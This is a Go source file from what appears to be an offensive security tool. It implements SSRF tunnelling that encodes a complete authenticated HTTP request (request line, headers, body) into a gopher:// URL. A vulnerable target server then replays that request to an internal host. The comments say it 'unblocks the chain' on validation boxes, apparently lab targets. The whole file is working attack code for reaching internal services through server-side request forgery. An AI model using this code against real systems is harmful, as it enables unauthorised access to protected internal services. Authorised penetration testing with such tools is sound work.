package traffic

// SSRF tunnelling for the session request layer (Artex enhancement #1).
//
// The recurring final blocker on the validation boxes was a stateful,
// authenticated POST tunnelled through a target SSRF primitive: the outer SSRF
// request was URL-parameter (GET) shaped, so the inner POST body was dropped and
// the login never landed. wrapSSRF turns an inner request (method + headers +
// body) into the outer SSRF request that actually carries it:
//
//   - "gopher": the inner request line, headers AND body are encoded into a
//     gopher:// URL placed in the SSRF parameter. The target's server-side
//     fetcher speaks gopher to the internal host and replays the raw bytes, so
//     an authenticated internal POST lands intact. This is the technique that
//     unblocks the chain.
//   - "urlparam": a plain ?url= fetcher. A GET is carried faithfully. A request
//     with a body cannot be carried by a GET-only fetcher, so wrapSSRF returns a
//     NOTE saying so instead of silently dropping the body (the old failure).

import (
	"fmt"
	"net/http"
	"net/url"
	"strings"
)

// ssrfTargetPlaceholder is substituted in an Endpoint template with the
// url-encoded inner/gopher URL.
const ssrfTargetPlaceholder = "{TARGET}"

// wrapSSRF rewrites inner into the outer SSRF request described by tun. It
// returns the outer ReplayRequest, a non-fatal note (e.g. a dropped body on a
// GET-only primitive), and an error only for a misconfigured tunnel.
func wrapSSRF(tun SSRFTunnel, inner ReplayRequest) (ReplayRequest, string, error) {
	endpoint := strings.TrimSpace(tun.Endpoint)
	if endpoint == "" {
		return ReplayRequest{}, "", replayInvalid("ssrf tunnel: endpoint is required")
	}
	outMethod := strings.TrimSpace(tun.Method)
	if outMethod == "" {
		outMethod = "GET"
	}

	switch strings.ToLower(strings.TrimSpace(tun.Kind)) {
	case "gopher":
		gopher, err := buildGopherURL(tun, inner)
		if err != nil {
			return ReplayRequest{}, "", err
		}
		outURL, err := placeTarget(endpoint, tun.Param, gopher)
		if err != nil {
			return ReplayRequest{}, "", err
		}
		// The body now lives inside the gopher payload; the outer request carries
		// none. Keep any outer headers the caller set on the SSRF endpoint itself.
		return ReplayRequest{
			Method:     outMethod,
			URL:        outURL,
			Headers:    inner.Headers, // outer-endpoint headers (auth to the SSRF app, etc.)
			ApplyRules: inner.ApplyRules,
		}, "tunnelled inner request through gopher SSRF (body preserved)", nil

	case "urlparam", "":
		innerURL := strings.TrimSpace(inner.URL)
		if innerURL == "" {
			return ReplayRequest{}, "", replayInvalid("ssrf tunnel: inner url is required")
		}
		outURL, err := placeTarget(endpoint, tun.Param, innerURL)
		if err != nil {
			return ReplayRequest{}, "", err
		}
		note := ""
		if m := strings.ToUpper(strings.TrimSpace(inner.Method)); m != "" && m != "GET" && m != "HEAD" {
			note = fmt.Sprintf("SSRF primitive is url-parameter (GET) based: the inner %s body could NOT be carried. "+
				"Use a gopher primitive (kind=gopher) to land an authenticated %s through SSRF.", m, m)
		}
		return ReplayRequest{
			Method:     outMethod,
			URL:        outURL,
			Headers:    inner.Headers,
			ApplyRules: inner.ApplyRules,
		}, note, nil

	default:
		return ReplayRequest{}, "", replayInvalid("ssrf tunnel: unknown kind %q (want gopher or urlparam)", tun.Kind)
	}
}

// buildGopherURL encodes the inner request as gopher://host:port/_<raw request>.
// The raw request is a complete HTTP/1.1 message — request line, headers (with a
// correct Content-Length), blank line and body — percent-encoded so the target's
// gopher fetcher replays it byte-for-byte to the internal host.
func buildGopherURL(tun SSRFTunnel, inner ReplayRequest) (string, error) {
	host := strings.TrimSpace(tun.InnerHost)
	if host == "" {
		return "", replayInvalid("ssrf tunnel: inner_host is required for a gopher tunnel (e.g. internal:5000)")
	}
	u, err := url.Parse(strings.TrimSpace(inner.URL))
	if err != nil {
		return "", replayInvalid("ssrf tunnel: inner url: %v", err)
	}
	reqURI := u.RequestURI()
	if reqURI == "" {
		reqURI = "/"
	}
	method := strings.TrimSpace(inner.Method)
	if method == "" {
		method = "GET"
	}

	var raw strings.Builder
	fmt.Fprintf(&raw, "%s %s HTTP/1.1\r\n", method, reqURI)
	// Host header: prefer an explicit Host from inner headers, else the tunnel's
	// inner host.
	hostHeader := host
	seen := map[string]bool{}
	for _, h := range inner.Headers {
		name := strings.TrimSpace(h.Name)
		canonical := http.CanonicalHeaderKey(name)
		if canonical == "Host" {
			hostHeader = strings.TrimSpace(h.Value)
			continue
		}
		// Content-Length is recomputed below; skip any caller-supplied one.
		if canonical == "Content-Length" || canonical == "Transfer-Encoding" {
			continue
		}
		if strings.ContainsAny(h.Value, "\r\n\x00") {
			return "", replayInvalid("ssrf tunnel: header %s contains a line break", name)
		}
		fmt.Fprintf(&raw, "%s: %s\r\n", canonical, h.Value)
		seen[canonical] = true
	}
	raw.WriteString("Host: " + hostHeader + "\r\n")
	if len(inner.Body) > 0 {
		fmt.Fprintf(&raw, "Content-Length: %d\r\n", len(inner.Body))
		if !seen["Content-Type"] {
			raw.WriteString("Content-Type: application/x-www-form-urlencoded\r\n")
		}
	}
	raw.WriteString("Connection: close\r\n")
	raw.WriteString("\r\n")
	raw.Write(inner.Body)

	encoded := gopherEncode(raw.String())
	return fmt.Sprintf("gopher://%s/_%s", host, encoded), nil
}

// gopherEncode percent-encodes every byte except the RFC 3986 unreserved set,
// matching what SSRF gopher payloads require (CRLF, spaces and all reserved
// characters must be encoded so the fetcher reconstructs the raw request exactly).
func gopherEncode(s string) string {
	const upper = "0123456789ABCDEF"
	var b strings.Builder
	b.Grow(len(s) * 3)
	for i := 0; i < len(s); i++ {
		c := s[i]
		if (c >= 'A' && c <= 'Z') || (c >= 'a' && c <= 'z') || (c >= '0' && c <= '9') ||
			c == '-' || c == '_' || c == '.' || c == '~' {
			b.WriteByte(c)
			continue
		}
		b.WriteByte('%')
		b.WriteByte(upper[c>>4])
		b.WriteByte(upper[c&0x0f])
	}
	return b.String()
}

// placeTarget inserts target into endpoint: substituting {TARGET} if present
// (target url-encoded), else adding/overriding query parameter param.
func placeTarget(endpoint, param, target string) (string, error) {
	if strings.Contains(endpoint, ssrfTargetPlaceholder) {
		return strings.ReplaceAll(endpoint, ssrfTargetPlaceholder, url.QueryEscape(target)), nil
	}
	if strings.TrimSpace(param) == "" {
		return "", replayInvalid("ssrf tunnel: endpoint has no %s placeholder and no param is set", ssrfTargetPlaceholder)
	}
	u, err := url.Parse(endpoint)
	if err != nil {
		return "", replayInvalid("ssrf tunnel: endpoint: %v", err)
	}
	q := u.Query()
	q.Set(param, target)
	u.RawQuery = q.Encode()
	return u.String(), nil
}
